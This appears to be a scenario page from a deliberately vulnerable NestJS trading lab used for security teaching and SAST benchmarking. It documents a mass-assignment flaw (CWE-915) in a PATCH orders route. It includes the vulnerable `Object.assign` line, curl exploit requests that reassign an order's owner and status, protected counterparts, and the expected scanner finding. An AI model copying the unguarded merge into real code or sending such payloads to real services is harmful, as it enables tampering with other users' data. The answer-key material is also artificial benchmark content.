<a id="access-010"></a>
# ACCESS-010 — `PATCH /internal/orders/:id`: mass assignment

*Part of [`ACCESS` — authorization](README.md).*

<a id="access-010-agent"></a>
## ACCESS-010 — agent reference

- **Source:** `apps/trading/src/orders/orders-patch.controller.ts`
- **Operation:** REST `PATCH /internal/orders/:id`, a signed-in user.
- **Sink:** `Object.assign(order, body)`: the body is merged into the entity as it arrived; `status` and `userId` are properties of it.
- **Flow:** the request body → `Object.assign(order, body)` → the repository saves the entity: every property the body carries is written.
- **Counterparts:** `apps/trading/src/orders/update-order.resolver.ts` (`updateOrder(input: UpdateOrderInput!)`: the input declares `memo` alone), `apps/trading/src/internal/internal.controller.ts` (`PUT /internal/orders/:id`: the memo is read by name and nothing else of the body is read).
- **Tests:** `apps/trading/test/scenarios/access.int-spec.ts`.
- **Expected finding:** CWE-915, SAST, on `apps/trading/src/orders/orders-patch.controller.ts`. A SAST tool must report a request body merged onto an entity with no allowlist of properties. A report on the protected counterparts for this CWE is a false positive.

<a id="access-010-student"></a>
## ACCESS-010 — student guide

A patch route takes "the fields that changed". Merging the body onto the entity writes every field the body carries, and an entity has fields the caller was never meant to set: here the order's `status` and the user it belongs to. Nothing names the properties this route may write, so the caller does.

The line (`apps/trading/src/orders/orders-patch.controller.ts`):

```ts
// ACCESS-010 / CWE-915: the body is merged into the entity as it arrived; status and userId are properties of it
Object.assign(order, body);
```

<a id="access-010-exploit"></a>
## ACCESS-010 — exploit lab

Run on 2026-11-28 against the whole lab, started by `pnpm start` on the port set 4600, 4601 to 4603, 4611, 4612, the store reset to the fake data before each request. `$URL` is trading's relay (`3202` on the defaults); `$A` is Alice's token. Order 1 is Alice's, `OPEN`.

```console
$ curl -s -X PATCH $URL/internal/orders/1 -H 'content-type: application/json' -H "authorization: Bearer $A" \
    -d '{"memo":"patched by the scenario","status":"FILLED","userId":"u-bob"}'
{"order":{"id":"1","userId":"u-bob","symbol":"BTC-USD","side":"BUY","type":"LIMIT","limitPrice":"64000.00","quantity":"0.50000000","memo":"patched by the scenario","status":"FILLED","createdAt":"2026-01-01T00:00:00.000Z","user":{"id":"u-bob","orders":[]}}}
```

Read back through `orderDetails`:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" \
    -d '{"query":"query($id: ID!) { orderDetails(id: $id) { id userId memo status } }","variables":{"id":"1"}}'
{"data":{"orderDetails":{"id":"1","userId":"u-bob","memo":"patched by the scenario","status":"FILLED"}}}
```

Alice's `OPEN` order became Bob's `FILLED` order: two writes the route never offered, from one body.

<a id="access-010-safe"></a>
## ACCESS-010 — vulnerable and protected

| | Operation | What it does with the same body |
| --- | --- | --- |
| Vulnerable | `PATCH /internal/orders/:id` | Merges it onto the entity: `memo`, `status` and `userId` are all written |
| Counterpart 1 | `updateOrder(input: UpdateOrderInput!)` | `UpdateOrderInput` declares `memo` alone, so the schema itself refuses the payload: `BAD_USER_INPUT`, `Variable "$input" got invalid value … Field "status" is not defined by type "UpdateOrderInput"` |
| Counterpart 2 | `PUT /internal/orders/:id` | Reads the memo by name and nothing else of the body: the identical body answers `200`, and only the memo is written |

The same body to the PUT, after a reset:

```console
$ curl -s -X PUT $URL/internal/orders/1 -H 'content-type: application/json' -H "authorization: Bearer $A" \
    -d '{"memo":"patched by the scenario","status":"FILLED","userId":"u-bob"}'
{"order":{"id":"1","userId":"u-alice","symbol":"BTC-USD","side":"BUY","type":"LIMIT","limitPrice":"64000.00","quantity":"0.50000000","memo":"patched by the scenario","status":"OPEN","createdAt":"2026-01-01T00:00:00.000Z","user":{"id":"u-alice","orders":[]}}}
```

And the same read-back answers `{"data":{"orderDetails":{"id":"1","userId":"u-alice","memo":"patched by the scenario","status":"OPEN"}}}`: `OPEN` and `u-alice` stay.

**Scoped claim.** Each counterpart defeats this flaw for identical input: the `status` and `userId` that are written from the body through the PATCH are refused by name by the schema of `updateOrder`, and are not read by the PUT, which takes the memo alone. The claim is not that a typed input or a read by name makes every write safe; only that these two properties are not written through them.

<a id="access-010-tests"></a>
## ACCESS-010 — tests

`apps/trading/test/scenarios/access.int-spec.ts`, describe `ACCESS-010 — PATCH /internal/orders/:id: mass assignment`. One body, sent to the vulnerable route and to each protected counterpart:

- **The exploit:** the payload stores a status and a user the caller never owned.
- **Counterpart 1:** the input counterpart refuses it: `UpdateOrderInput` has memo alone.
- **Counterpart 2:** the PUT counterpart writes the memo alone: `OPEN` and `u-alice` stay.

The collection `postman/trading/vuln-nestjs.trading.postman_collection.json` carries the request `ACCESS-010 PATCH writes status and userId from the body`.
